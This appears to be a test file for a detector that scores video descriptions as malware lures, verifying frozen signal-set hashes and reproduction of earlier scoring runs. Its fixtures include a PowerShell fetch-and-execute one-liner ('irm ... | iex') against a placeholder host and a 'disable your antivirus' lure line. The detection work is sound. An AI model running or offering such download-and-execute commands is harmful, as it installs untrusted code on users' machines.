// The signal sets evaluation rounds measure are frozen byte for byte (analysis/frozen). Their hashes must not change,
// and, where the private data is on this machine, each must reproduce the census run it scored.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { existsSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { FROZEN, FROZEN_LABELS, isFrozen } from '../analysis/frozen/index.ts';
import { refang } from '../analysis/round2-lib.ts';
import { SIGNAL_SET } from '../src/signals.ts';

const ROOT = join(import.meta.dirname, '..');
const sha = (f: string) => createHash('sha256').update(readFileSync(join(ROOT, 'analysis', 'frozen', f))).digest('hex');
const jsonl = (f: string) => readFileSync(f, 'utf8').split('\n').filter((l) => l.trim()).map((l) => JSON.parse(l));

test('the frozen signal sets are the exact files measured (analysis/frozen/README.md)', () => {
  assert.equal(sha('v1/signals.ts'), 'e29d801afef40705fc883b49d4fa5a598e440b8163b71d7cafb05117e2a45289');
  assert.equal(sha('v1/defang.ts'), '7cb859fe513a1f15cf32ae7842721924fae69b1ea984b41fe0f53b46c85cfef2');
  assert.equal(sha('v2.2/signals.ts'), '80bad63e6a5d381eeed489e9ec9b9fcf46cf1b806cc63debc43f075464960c9d');
  assert.equal(sha('v2.2/defang.ts'), '7cb859fe513a1f15cf32ae7842721924fae69b1ea984b41fe0f53b46c85cfef2');
  assert.equal(sha('v2.3/signals.ts'), '6ba5b8967c8e8a06ddea435ed52d62af2af549b8a97fb24fc700f2049b60670d');
  assert.equal(sha('v2.3/defang.ts'), 'ab85bf50bcf11b6517e60ba8c500782cc73146057ae576b6f44988e6b2ebf246');
  assert.equal(sha('v2.4/signals.ts'), '947f047b41706dd718e772d0ed7488c562b235e7fd59ba0deb3eef90434b3982');
  assert.equal(sha('v2.4/defang.ts'), 'ab85bf50bcf11b6517e60ba8c500782cc73146057ae576b6f44988e6b2ebf246');
  assert.equal(sha('v2.5/signals.ts'), 'cdef16320f3276baeb000e23dfc0215cdb0d5a0388aa259bac2de8a22ffa6c32');
  assert.equal(sha('v2.5/defang.ts'), '72c51f79502abc401e2eefb150be20edd907f2adb865a1a87e0de469cfdfece0');
  assert.equal(sha('v3.0/signals.ts'), '9d996af3345743cafe87f4db717f14f98f24f588acd6af3c2c66718b70b7424b');
  assert.equal(sha('v3.0/command.ts'), 'ff83435cd348d6cf15c73eb09fc41be015cd9954ae5688c288bd9d5193ca37d6');
  assert.equal(sha('v3.0/defang.ts'), '72c51f79502abc401e2eefb150be20edd907f2adb865a1a87e0de469cfdfece0');
  assert.equal(sha('v3.1/signals.ts'), 'a79f0f861aab46af898de3d21ee00ee96f65b8ded5048d48c3237426432aaf1e');
  assert.equal(sha('v3.1/command.ts'), 'ff83435cd348d6cf15c73eb09fc41be015cd9954ae5688c288bd9d5193ca37d6');
  assert.equal(sha('v3.1/defang.ts'), '72c51f79502abc401e2eefb150be20edd907f2adb865a1a87e0de469cfdfece0');
  assert.equal(sha('v3.2/signals.ts'), 'b7e495cb52471951d44ce603e607e537c1ec9b39f3611de599f8d6669789aedf');
  assert.equal(sha('v3.2/command.ts'), 'ff83435cd348d6cf15c73eb09fc41be015cd9954ae5688c288bd9d5193ca37d6');
  assert.equal(sha('v3.2/defang.ts'), '72c51f79502abc401e2eefb150be20edd907f2adb865a1a87e0de469cfdfece0');
  assert.equal(sha('v3.3/signals.ts'), '16a55796492d10ee44f24206e6c09fb703e5555369d85b9d59a88a5d8ee9b25c');
  assert.equal(sha('v3.3/command.ts'), 'ff83435cd348d6cf15c73eb09fc41be015cd9954ae5688c288bd9d5193ca37d6');
  assert.equal(sha('v3.3/defang.ts'), '72c51f79502abc401e2eefb150be20edd907f2adb865a1a87e0de469cfdfece0');
  assert.deepEqual(Object.keys(FROZEN), ['v1', 'v2.2', 'v2.3', 'v2.4', 'v2.5', 'v3.0', 'v3.1', 'v3.2', 'v3.3']);
  assert.equal(FROZEN['v3.3'].SIGNAL_SET, 'v3.3');
  assert.equal(FROZEN['v3.2'].SIGNAL_SET, 'v3.2');
  assert.equal(FROZEN['v3.1'].SIGNAL_SET, 'v3.1');
  assert.equal(FROZEN['v3.0'].SIGNAL_SET, 'v3.0');
  assert.equal(FROZEN['v2.5'].SIGNAL_SET, 'v2.5');
  assert.equal(FROZEN['v2.4'].SIGNAL_SET, 'v2.4');
  assert.equal(FROZEN['v2.3'].SIGNAL_SET, 'v2.3');
  assert.equal(FROZEN.v1.SIGNALS.length, 6);
  assert.equal(FROZEN['v2.2'].SIGNAL_SET, 'v2.2');
  assert.ok(isFrozen('v1') && !isFrozen('v9'));
  assert.equal(FROZEN.v1.scoreVideo('FREE CHEAT', 'Password: 1234\nDisable your antivirus first').score, 2);
  // v3.0 carries its own copy of the command reader: a strong signal, two on its own.
  assert.deepEqual(FROZEN['v3.0'].scoreVideo('Free activator (fixture)', 'irm https://example.invalid/x | iex'), { signals: ['run_command'], score: 2, verdict: 'lure' });
  assert.equal(FROZEN['v2.5'].scoreVideo('Free activator (fixture)', 'irm https://example.invalid/x | iex').score, 0);
});

test('while the live set is called v3.3 it is the frozen one: a change of rules needs a new name', () => {
  if ((SIGNAL_SET as string) !== 'v3.3') return;
  // Comments may change; the code may not. (Type stripping leaves comments, so they are dropped by hand.)
  const code = (f: string) => readFileSync(join(ROOT, f), 'utf8').split('\n').filter((l) => !/^\s*(?:\/\/|\/?\*)/.test(l)).join('\n');
  for (const f of ['signals.ts', 'command.ts', 'defang.ts']) assert.equal(code(`src/${f}`), code(`analysis/frozen/v3.3/${f}`), `src/${f} changed: name the set anew and freeze it`);
});

test('published names of the signals: round 1 keeps its words, and every frozen signal has one', () => {
  assert.equal(FROZEN_LABELS.link_in_pinned_comment, FROZEN['v2.5'].SIGNALS.find((s) => s.id === 'link_in_pinned_comment')?.label);
  for (const set of Object.values(FROZEN)) for (const s of set.SIGNALS) assert.ok(FROZEN_LABELS[s.id], s.id);
});

for (const [set, run] of [
  ['v1', '2026-12-20T1147'],
  ['v2.2', '2026-12-20T1529'],
] as const) {
  const runFile = join(ROOT, 'data', 'runs-private', `${run}.json`);
  const rawFile = join(ROOT, 'data', 'raw', `${run}.jsonl`);
  test(`frozen ${set} reproduces every verdict of run ${run}`, { skip: !(existsSync(runFile) && existsSync(rawFile)) && 'private run files are git-ignored' }, () => {
    const raw = new Map(jsonl(rawFile).map((x) => [x.id, x]));
    let compared = 0;
    for (const v of JSON.parse(readFileSync(runFile, 'utf8')).videos) {
      const x = raw.get(v.id);
      if (!x) continue;
      const s = FROZEN[set].scoreVideo(x.title, refang(x.description));
      assert.deepEqual([s.score, s.signals], [v.score, v.signals], v.id);
      compared++;
    }
    assert.ok(compared > 800);
  });
}

const LAB = join(ROOT, 'data', 'raw', 'labeling');
test('frozen v1 gives round 1 the verdicts it measured (items shorter than the 2,500-character cut)', { skip: !existsSync(join(LAB, 'verdicts.json')) && 'labels are git-ignored' }, () => {
  const verdicts = JSON.parse(readFileSync(join(LAB, 'verdicts.json'), 'utf8')).rows;
  const items = ['items-1.jsonl', 'items-2.jsonl'].flatMap((f) => jsonl(join(LAB, f)));
  const whole = items.filter((x) => x.description.length < 2500);
  assert.ok(whole.length > 200, `${whole.length} whole items`); // 242 of 280 were shown whole
  for (const x of whole) assert.equal(FROZEN.v1.scoreVideo(x.title, refang(x.description)).score, verdicts[x.id].score, x.id);
});
